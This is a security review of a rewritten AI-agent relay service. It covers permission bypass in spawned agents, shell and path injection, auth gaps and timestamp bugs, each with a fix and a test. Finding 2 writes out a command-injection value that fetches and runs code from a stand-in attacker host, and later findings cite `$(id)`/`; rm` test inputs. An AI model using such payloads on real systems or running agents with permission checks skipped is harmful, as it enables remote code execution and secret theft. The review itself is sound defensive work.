# Review notes

This repository is a rewrite of an AI-generated service, a single
`claude_chat_api.py` plus a small companion `idea_drop.py`, that ran in a
private deployment. This document lists what a review of that code found, why
each finding matters, what was changed and which test demonstrates the change.

Two revisions of the original are cited:

- **first** - the first generated revision (1,056 lines, private commit `76f1d07`);
- **live** - the working copy that was running when this rewrite was made
  (1,900 lines). Some defects in *first* had already been patched in *live*;
  where that is the case it is stated.

Line numbers refer to `claude_chat_api.py` unless another file is named. The
original source is not published because it contains host-specific values;
snippets below are quoted with those values removed and are otherwise verbatim.
Test names refer to functions under `tests/`.

## Summary

| # | Finding | Severity | Fixed in | Test |
| --- | --- | --- | --- | --- |
| 1 | Spawned agents always ran with permission checks disabled | Critical | `spawn.py` | `test_default_command_line_is_restricted` |
| 2 | Shell injection through the spawn launcher script | Critical | `spawn.py` | `test_spawn_input_is_validated` |
| 3 | Spawn accepted any directory on the host | High | `spawn.py` | `test_directory_must_be_inside_a_spawn_root` |
| 4 | Spawned process inherited the service's bearer token | High | `spawn.py` | `test_child_environment_withholds_relay_secrets` |
| 5 | Routes reachable without a token | High | `auth.py`, `app.py` | `test_protected_route_rejects_missing_and_wrong_credentials` |
| 6 | Loopback self-calls without credentials | Medium | `mcp/tools.py` | `test_owner_thread_tools_round_trip` |
| 7 | Non-constant-time secret comparison | Medium | `auth.py` | `test_token_comparison_is_constant_time` |
| 8 | Active-agent window compared timestamps as strings | High | `storage/agents.py` | `test_active_window_is_correct_across_timezones` |
| 9 | `since` filters compared timestamps as strings | High | `timeutil.py` | `test_since_compares_instants_not_strings` |
| 10 | Two posts in one second overwrote each other | High | `storage/messages.py` | `test_same_sender_same_instant_does_not_overwrite` |
| 11 | Path traversal and glob injection in names | High | `validation.py` | `test_thread_name_traversal_is_rejected` |
| 12 | Header injection in stored files | Medium | `validation.py` | `test_heartbeat_input_is_validated` |
| 13 | Hard-coded paths, hostname, ports and a default password | High | `config.py` | `test_defaults_are_loopback_and_spawn_off` |
| 14 | Unescaped query forwarded to a backend | Medium | `backends.py` | `test_memory_tools_forward_with_encoded_query_and_token` |
| 15 | No size limits | Medium | `app.py` | `test_message_size_cap` |
| 16 | Responses disclosed server paths and configuration | Low | `routes/` | `test_responses_never_expose_server_paths` |
| 17 | OAuth: no lockout, owner-equivalent tokens, open registration | High | removed | `test_route_table_matches_the_application` |
| 18 | Wildcard CORS with credentials | Medium | removed | - |
| 19 | Duplicate and dead routes; stale documentation | Low | removed | `test_route_table_matches_the_application` |
| 20 | Documented `session_id` filter did not exist | Low | `storage/transcript.py` | `test_turns_are_filed_by_utc_day_and_returned_newest_first` |
| 21 | Errors swallowed silently; background task not retained | Low | several | `test_corrupt_record_is_skipped_not_fatal` |

## Findings

### 1. Spawned agents always ran with permission checks disabled

*live* line 659, inside a generated bash script:

```
{CLAUDE_BIN} --print --dangerously-skip-permissions --model {model} "$(cat {prompt_file})" >> {log_file} 2>&1
```

**Problem.** Every holder of the bearer token had unrestricted remote code
execution on the host as the service user: `POST /spawn-claude-code` with a
task such as "print the SSH private key" would do it. There was no way to run
a spawned agent with less.

**Fix.** Spawning is disabled unless configured. By default the child runs in
`--permission-mode dontAsk`, no MCP servers and a shipped settings file that
allows read-only tools and denies the rest. The dangerous flag is used only when
`RELAY_SPAWN_SKIP_PERMISSIONS=true`, which logs a warning at start-up.
Spawn routes and the MCP spawn tool require the owner token.

**Tests.** `test_spawn_is_disabled_by_default`,
`test_default_command_line_is_restricted`,
`test_skip_permissions_only_with_explicit_opt_in`, `test_guest_token_cannot_spawn`,
`test_guest_cannot_call_owner_tools`.

**Manual check.** One real spawn was run through `SpawnManager` with Claude
Code 2.1.345 in a scratch directory containing one text file. The task asked
the agent to read the file, run `echo hi > bash_proof.txt`, and create a
second file with an edit tool. Result: exit code 0; the file content was
reported; the shell call returned "No such tool available: Bash"; no edit
tool was available; the directory still held only the original file.

**Residual risk.** That is a single run on one CLI version; the automated
tests assert the command line with the subprocess mocked. The service
account's own Claude Code settings are still loaded, so an allow rule there
could permit a tool the shipped deny list does not name, and `Read` is not
confined to the working directory.

### 2. Shell injection through the spawn launcher script

*live* lines 650-664 wrote a bash script with request fields formatted into it:

```
echo "Requested by: {req.requested_by}" >> {shlex.quote(str(log_file))}
```

**Problem.** The log path was quoted but `requested_by` was not, and it sits
inside double quotes, where the shell still expands `$(...)`. A request with
`"requested_by": "$(curl attacker.example | sh)"` ran that command, with or
without the permission flag in finding 1. The prompt was also passed on the
command line, visible to every local user in the process list.

**Fix.** No shell and no script. The child is started with
`asyncio.create_subprocess_exec` and a fixed argument vector; the task goes to
the child's stdin; `requested_by` and `name` must match the name pattern.

**Tests.** `test_spawn_input_is_validated` (includes `$(id)` and `; rm`),
`test_default_command_line_is_restricted` (asserts argv, stdin, no `shell`).

### 3. Spawn accepted any directory on the host

*live* lines 629-631 checked only that the directory existed.

**Problem.** A caller chose where the agent ran, including a home directory or `/`.

**Fix.** `RELAY_SPAWN_ROOTS` lists allowed roots; the requested path is
resolved (following symlinks and `..`) and must lie inside one. Unknown model
names are rejected rather than silently replaced with a default (*live* line 635).

**Test.** `test_directory_must_be_inside_a_spawn_root` (sibling-prefix,
`..` and symlink cases).

### 4. Spawned process inherited the service's bearer token

*live* line 673 started the launcher with no `env=` argument.

**Problem.** The child received the whole service environment, including the
variable holding the bearer token. An agent told to print its environment
would write the token into a log readable over the API.

**Fix.** The child environment omits every `RELAY_*` variable.

**Test.** `test_child_environment_withholds_relay_secrets`.

### 5. Routes reachable without a token

Four separate ways:

- *first* lines 77-79 and *live* lines 188-189: `if not TOKEN: return`. With
  no token configured every route, spawn included, was open. *live* added a
  start-up refusal for non-loopback binds (lines 1886-1890) but kept the open
  mode on loopback, where any local process or a reverse proxy could reach it.
- The framework's `/docs`, `/redoc` and `/openapi.json` were never disabled
  (*live* line 168), so the full route and schema listing was public.
- The OAuth routes were unauthenticated by design (finding 17).
- Authentication was a function each handler had to remember to call
  (`check_token(authorization)` as the first line of 24 handlers).

**Fix.** The service does not start without a token of at least 32
characters. Documentation routes are disabled. Authentication is a dependency
attached to each router, and `create_app` raises if a router is mounted
without its guard, so forgetting is a start-up error rather than an open route.

**Tests.** `test_route_table_matches_the_application` (a hand-written scope
table must equal the application's operations),
`test_protected_route_rejects_missing_and_wrong_credentials` (every route),
`test_owner_route_rejects_guest_token`, `test_api_documentation_routes_are_not_served`,
`test_unguarded_router_stops_the_application_from_starting`,
`test_serve_refuses_to_start_without_a_token`,
`test_owner_token_is_required_and_must_be_strong`.

### 6. Loopback self-calls without credentials

*first* lines 1015-1038: MCP tools called the service's own HTTP routes:

```
return await _proxy_post(f"http://127.0.0.1:{BIND_PORT}/spawn-claude-code", {...})
```

**Problem.** No `Authorization` header was forwarded. With a token configured
the inner call got 401, which `_proxy_post` reported as "backend unreachable",
so three tools were broken in exactly the secure configuration and worked only
in open mode. *live* had replaced these with in-process calls (lines 1466-1483).

**Fix.** Tools and routes call the same store objects directly; there is no
HTTP hop and no second authentication decision.

**Tests.** `test_owner_thread_tools_round_trip`, `test_agents_active_tool`.

### 7. Non-constant-time secret comparison

*first* line 83 (`if given != TOKEN`), `idea_drop.py` line 49 (same, still
present in *live*), and *live* line 1653 (`if password != OAUTH_USER_PASSWORD`).

**Problem.** `!=` on strings returns at the first differing byte, which leaks
how much of a guess was correct through response timing. *live* fixed the main
token check (line 197) but not the other two.

**Fix.** One comparison path: SHA-256 digests compared with
`hmac.compare_digest`; every token record is compared before returning.

**Test.** `test_token_comparison_is_constant_time`.

### 8. Active-agent window compared timestamps as strings

*live* lines 344 and 1030-1038:

```
def iso_now() -> str:
    return datetime.now(timezone.utc).astimezone().isoformat()
...
cutoff = (datetime.now(timezone.utc) - timedelta(minutes=5)).isoformat()
...
if hb and hb >= cutoff:
```

**Problem.** Heartbeats were stored in the host's local offset and the cutoff
was in UTC; they were compared as text. On a host east of UTC the local
wall-clock string is "later" than the UTC one, so an agent stayed "active" for
hours after its last heartbeat (11 hours at UTC+11). West of UTC a live agent
never appeared. An orchestrator relying on this list assigned work to dead
sessions.

**Fix.** All timestamps are aware UTC datetimes, compared as datetimes.
Records with any offset are placed correctly; records without one are rejected.
Ruff's `DTZ` rules make a naive `datetime` a lint error.

**Tests.** `test_active_window_is_correct_across_timezones` fails on the
original logic; `test_original_string_comparison_gets_these_cases_wrong` runs
the original comparison on the same inputs and shows the wrong answers;
`test_heartbeat_ages_out_of_the_window`.

### 9. `since` filters compared timestamps as strings

*live* line 377 (`if since and mtime_iso < since`), line 861 (transcript) and
line 396 (sorting by the timestamp string).

**Problem.** Same class as finding 8. The server-side value was a UTC string
and `since` was whatever the client sent, typically the local-offset
`timestamp` it had just been given by the same API. Messages were skipped or
repeated depending on the offset. A malformed `since` was not an error; it
just compared as text.

**Fix.** `since` is parsed to an aware datetime (400 if malformed or naive)
and compared with the message's own timestamp. It is exclusive, so a poller
passing the last timestamp it saw gets only newer messages. A `+` that a
query-string parser turned into a space is restored.

**Tests.** `test_since_compares_instants_not_strings` (fails on the original),
`test_since_is_exclusive_and_supports_polling`,
`test_since_with_unescaped_plus_in_query_string`,
`test_since_rejects_malformed_and_naive_values`,
`test_parse_normalises_every_offset_to_the_same_instant`.

### 10. Two posts in one second overwrote each other

*live* lines 532-537 and 553:

```
ts_filename = ts.strftime("%Y-%m-%d-%H-%M-%S")
filename = f"{from_safe}-{ts_filename}.md"
...
atomic_write_text(target, body)
```

**Problem.** The filename had one-second resolution and the write was an
atomic *replace*. Two messages from one sender in the same second produced
the same name and the second silently replaced the first; both callers got a
success response. This was observed in the production deployment on the day
this rewrite started. Pending questions (line 746) and spawn handles (line
639) had the same pattern.

**Fix.** Filenames carry a microsecond UTC timestamp and a random suffix, and
files are created with a hard link, which fails if the name exists; on a
collision a new suffix is drawn. An existing message cannot be replaced.

**Tests.** `test_same_sender_same_instant_does_not_overwrite` (frozen clock),
`test_filename_collision_retries_and_never_replaces`,
`test_post_gives_up_rather_than_overwrite`, `test_create_exclusive_refuses_to_replace`,
`test_question_lifecycle`.

### 11. Path traversal and glob injection in names

*first* lines 298-301 passed the caller's filename to `glob()`:

```
candidates = list(CHAT_DIR.glob(filename))
candidates.extend(threads_dir.glob(f"**/{filename}"))
```

*live* lines 337-340 sanitised names with a character filter that allows dots:

```
s = re.sub(r"[^a-zA-Z0-9._-]", "-", s)
return s.strip("-")[:120] or "unnamed"
```

**Problem.** In *first*, `*` as a filename returned an arbitrary message.
In *live*, `safe_filename("..")` is `".."`: `POST /messages` with thread `..`
wrote into the parent of the threads directory, and `GET /messages?thread=..`
listed Markdown files from the data root, which held private context
documents. The MCP path rejected leading dots (line 1317) but the REST path
did not. Invalid names were silently rewritten, so `a/b` and `a-b` were the
same thread. A message was looked up by filename across *all* threads (lines
500-507), so a caller did not need to know which thread it was in.

**Fix.** Names must match an allowlist pattern that cannot produce `.`, `..`
or a separator, and are rejected otherwise. Every constructed path is resolved
and checked to be inside its base directory. Messages are addressed by thread
and filename.

**Tests.** `test_thread_name_traversal_is_rejected`,
`test_message_filename_traversal_is_rejected`,
`test_agent_identifier_traversal_is_rejected`,
`test_store_validates_names_without_the_http_layer`,
`test_symlink_out_of_the_data_directory_is_refused`, `test_unknown_handles`.

### 12. Header injection in stored files

*live* line 750 (`f"from: {q.from_}"`) and `idea_drop.py` lines 89-90 wrote
request fields into a `key: value` header block without removing newlines.

**Problem.** A value containing a newline added or overrode header fields in
the stored file, for example forging the `from:` line that other agents trust.

**Fix.** Fields stored on one line are validated as single-line; identities
use the name pattern; questions and ideas are stored as JSON.

**Tests.** `test_heartbeat_input_is_validated`,
`test_sender_and_recipient_are_validated`, `test_question_errors`.

### 13. Hard-coded paths, hostname, ports and a default password

*live* lines 59-68 defaulted the data directory, the Claude binary and the
OAuth issuer to one machine's home directory, volume and private hostname,
bound to `0.0.0.0`, and included a fallback password literal for the OAuth
form. Backend addresses were literals (lines 1448-1458, 1222).

**Problem.** The code ran on one machine only; a deployment that forgot one
variable got a guessable password; the repository disclosed the host's layout.

**Fix.** All configuration comes from the environment and is validated at
start-up. The default bind is loopback. There are no credential defaults.
`.env.example` is tested to list exactly the variables the code reads.

**Tests.** `test_defaults_are_loopback_and_spawn_off`,
`test_invalid_values_are_rejected`,
`test_env_example_documents_exactly_the_variables_the_code_reads`.

### 14. Unescaped query forwarded to a backend

*first* line 1008: `_proxy_get(f"http://127.0.0.1:<port>/search?q={q}")`.

**Problem.** `q` containing `&`, `#` or `%` changed the backend request (extra
parameters, truncated query). *live* had moved to `params=` (line 1458).

**Fix.** Kept as `params=`; the base URL comes only from configuration and
paths are fixed. Backend errors no longer return the backend URL to the caller
(*live* lines 1204-1206 did).

**Tests.** `test_memory_tools_forward_with_encoded_query_and_token`,
`test_memory_backend_failures_do_not_leak_the_backend_address`.

### 15. No size limits

**Problem.** Only guest posts over MCP were capped (*live* line 1404). Any
other body was limited by memory alone, and `POST /turn` re-read the whole
day file after every append to count lines (line 835).

**Fix.** Request bodies need a `Content-Length` within `RELAY_MAX_BODY_BYTES`;
message, turn and task bodies are capped in bytes; list sizes and field
lengths are bounded in the request models; unknown fields are rejected.

**Tests.** `test_message_size_cap`, `test_body_without_content_length_is_refused`,
`test_turn_validation_and_limits`, `test_task_limits`, `test_unknown_fields_are_rejected`.

### 16. Responses disclosed server paths and configuration

*live* lines 384, 512, 558 and others returned `"path": str(p)`; the
unauthenticated `/health` returned the data directory and whether auth was on
(lines 426-429).

**Fix.** Responses identify things by thread, filename, id or handle.
`/health` returns status, service name and version.

**Tests.** `test_responses_never_expose_server_paths`,
`test_health_is_open_and_reveals_no_configuration`.

### 17. OAuth: no lockout, owner-equivalent tokens, open registration

*live* lines 1489-1764 implemented an OAuth 2.1 authorization server.

**Problems.** The approval form's password check (line 1653) had no attempt
limit or delay, so it could be brute-forced, and its fallback value was in the
source (finding 13). A token issued this way passed `check_token` (lines
199-203) and so had every owner capability including spawn; the `mcp` scope
restricted nothing. Client registration was open to anyone who could reach the
port (line 1530). Refresh tokens never expired. `state` was HTML-escaped
rather than URL-encoded when appended to the redirect (line 1684).

**Decision.** OAuth is not part of this version. A correct implementation
needs scoped tokens, lockout, client approval and expiry, with tests for each;
shipping the original would mean shipping the most exposed code with the least
review. Guest tokens cover the delegated-access case with a much smaller
surface.

**Test.** `test_route_table_matches_the_application` shows no OAuth route exists.

### 18. Wildcard CORS with credentials

*live* lines 175-181 set `allow_origins=["*"]` with `allow_credentials=True`.

**Problem.** It invited any web page to call the API from a visitor's
browser. Nothing used it.

**Fix.** No CORS middleware. Clients are not browsers.

### 19. Duplicate and dead routes; stale documentation

- `GET /status` (*live* lines 1053-1070) was marked deprecated in favour of
  `/agents`, and `POST /heartbeat` (lines 589-603) fed it: two registries with
  different record shapes, one of them unread.
- `/mcp/tools/list` and `/mcp/tools/call` duplicated the JSON-RPC endpoint.
- The module docstring (lines 8-27) and the service README described an old
  port and omitted about half the routes; the README carried a "this is out
  of date" banner above unchanged content.
- Unused imports and an unused exception variable (line 374).

**Fix.** One registry, one MCP endpoint. The README's route table and tool
table are checked against the application by tests.

**Tests.** `test_route_table_matches_the_application`,
`test_readme_tool_table_is_generated_from_the_registry`,
`test_review_notes_cite_tests_that_exist`.

### 20. Documented `session_id` filter did not exist

The bootstrap document told agents to recover context with
`GET /transcript/recent?session_id=...`. The handler (*live* lines 871-881)
declared `since`, `limit` and `from` only.

**Problem.** The framework ignores unknown query parameters, so the call
succeeded and returned every session's turns. The caller could not tell.

**Fix.** `session_id` is implemented.

**Test.** `test_turns_are_filed_by_utc_day_and_returned_newest_first`.

### 21. Errors swallowed silently; background task not retained

- `except Exception` in 17 places, most followed by `continue` or `pass` (for example *live*
  lines 374-375, 735-736, 1019-1020) hid unreadable files with no log line.
- *live* line 683, `asyncio.create_task(runner())`, kept no reference to the
  task. The event loop holds tasks weakly, so the watcher could be collected
  before the child exited, leaving the concurrency counter wrong.
- A guest store that failed to parse was treated as "no guests" silently.

**Fix.** Narrow exception types; skipped files are logged with their name;
watcher tasks are held until done; the guest store fails closed and logs why.

**Tests.** `test_corrupt_record_is_skipped_not_fatal`,
`test_files_that_are_not_messages_are_skipped`,
`test_malformed_transcript_lines_are_skipped`,
`test_corrupt_guest_store_fails_closed`, `test_concurrency_limit_and_listing`,
`test_missing_executable_is_reported_and_frees_the_slot`.

## What the original did well

Kept, because they were right: atomic write-then-rename with `fsync`; guest
tokens stored as hashes and fail-closed by construction; tool failures
returned to the model as results rather than protocol errors; and the
instruction to reading agents that message bodies are information, not
commands.

## What this review did not cover

- No automated test runs a real Claude Code process. The restricted default
  was checked with one manual spawn (finding 1); beyond that it is verified at
  the command-line level only.
- No load, fuzz or concurrency-stress testing; the collision tests force the
  race deterministically instead.
- Timing behaviour of the token comparison is asserted structurally (which
  function is called, on what), not measured.

## Later change: scoped tokens (0.2)

The guest tokens described above were replaced by scoped tokens
(`tokens.py`, `scopes.py`, `access.py`, `audit.py`); the design is in
[SCOPES.md](SCOPES.md). Where this document says "guest", read "scoped
token". Test names cited above still exist and now exercise the scoped-token
code. Two behaviours changed on purpose: a thread outside a token's grants
answers 404 "not found" where a guest got 403, and the agent registry is open
to scoped tokens that hold `agents:read` / `agents:write`.
